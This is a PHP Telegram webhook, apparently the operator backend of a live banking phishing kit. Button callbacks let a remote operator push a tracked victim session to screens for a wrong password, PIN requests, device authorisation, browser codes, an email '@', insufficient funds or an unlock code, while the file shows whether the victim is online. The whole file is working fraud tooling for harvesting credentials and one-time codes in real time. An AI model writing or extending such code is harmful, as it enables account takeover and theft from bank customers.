<?php
require_once __DIR__ . '/config.php';

$raw = file_get_contents('php://input');
$update = json_decode((string)$raw, true);
if (!is_array($update) || empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cq = $update['callback_query'];
$cqId = (string)($cq['id'] ?? '');
$data = (string)($cq['data'] ?? '');
$chatId = (string)($cq['message']['chat']['id'] ?? CHAT_ID);
$msgId = $cq['message']['message_id'] ?? null;

$partes = explode('|', $data);
if (count($partes) !== 3 || $partes[0] !== 'act') {
    telegramRequest('answerCallbackQuery', ['callback_query_id' => $cqId]);
    exit;
}

$accion = $partes[1];
$sid = limpiarId($partes[2]);

$sesiones = cargarSesiones();
if ($sid === '' || !isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    telegramRequest('answerCallbackQuery', [
        'callback_query_id' => $cqId,
        'text' => 'Sesión no encontrada',
        'show_alert' => false,
    ]);
    exit;
}

$s =& $sesiones[$sid];
$s['chat_id'] = $chatId;
if ($msgId) {
    $s['message_id'] = $msgId;
}

// Al tocar el botón se evalúa y muestra si el usuario está en línea o desconectado
$enLinea = estaEnLinea($s);
$s['estado_conexion'] = $enLinea ? '🟢 Activo' : '⚪ Desconectado';
$s['error'] = false;
$aviso = $enLinea ? 'Usuario en línea' : 'Usuario desconectado';

switch ($accion) {
    case 'no_existe':
        $s['estado'] = '🚫 Usuario no existe';
        $s['destino'] = 'login_no_existe';
        $s['error'] = true;
        $aviso = "Usuario no existe ({$s['estado_conexion']})";
        break;

    case 'pass_err':
        $intentos = ((int)($s['intentos_pass_err'] ?? 0)) + 1;
        $s['intentos_pass_err'] = $intentos;

        if ($intentos >= 3) {
            $s['estado'] = '🔒 Usuario bloqueado (3/3)';
            $s['destino'] = 'bloqueado';
            $s['error'] = true;
            $aviso = "Usuario bloqueado ({$s['estado_conexion']})";
        } else {
            $restantes = 3 - $intentos;
            $s['estado'] = "🔑 Clave errónea ({$intentos}/3)";
            $s['destino'] = 'login_pass_err';
            $s['error'] = true;
            $aviso = "Clave errónea, restan {$restantes} ({$s['estado_conexion']})";
        }
        break;

    case 'pin':
        $s['estado'] = '🔢 Solicitando PIN';
        $s['destino'] = 'pin';
        $aviso = "Solicitando PIN ({$s['estado_conexion']})";
        break;

    case 'pin_err':
        $s['estado'] = '❌ PIN incorrecto';
        $s['destino'] = 'pin_err';
        $s['error'] = true;
        $aviso = "PIN incorrecto ({$s['estado_conexion']})";
        break;

    case 'dev_ok':
        $s['estado'] = '✅ Dispositivo autorizado';
        $s['destino'] = 'dispositivo_ok';
        $aviso = "Dispositivo autorizado ({$s['estado_conexion']})";
        break;

    case 'dev_err':
        $s['estado'] = '⛔ Dispositivo no autorizado';
        $s['destino'] = 'dispositivo_err';
        $s['error'] = true;
        $aviso = "Dispositivo no autorizado ({$s['estado_conexion']})";
        break;

    case 'nav_code':
        $s['estado'] = '🌐 Solicitando código de navegador';
        $s['destino'] = 'navegador';
        $aviso = "Código navegador ({$s['estado_conexion']})";
        break;

    case 'arroba':
        $s['estado'] = '📧 Solicitando @';
        $s['destino'] = 'arroba';
        $aviso = "Solicitando @ ({$s['estado_conexion']})";
        break;

    case 'fondos_insuf':
        $s['estado'] = '💰 Fondos insuficientes';
        $s['destino'] = 'login_fondos_insuf';
        $s['error'] = true;
        $aviso = "Fondos insuficientes ({$s['estado_conexion']})";
        break;

    case 'desbloquear':
        $s['estado'] = '🔓 Solicitando código de desbloqueo';
        $s['destino'] = 'desbloquear';
        $aviso = "Desbloquear ({$s['estado_conexion']})";
        break;
}

actualizarTarjetaTelegram($sid, $s, false);
guardarSesiones($sesiones);

telegramRequest('answerCallbackQuery', [
    'callback_query_id' => $cqId,
    'text' => $aviso,
    'show_alert' => false,
]);

echo 'OK';
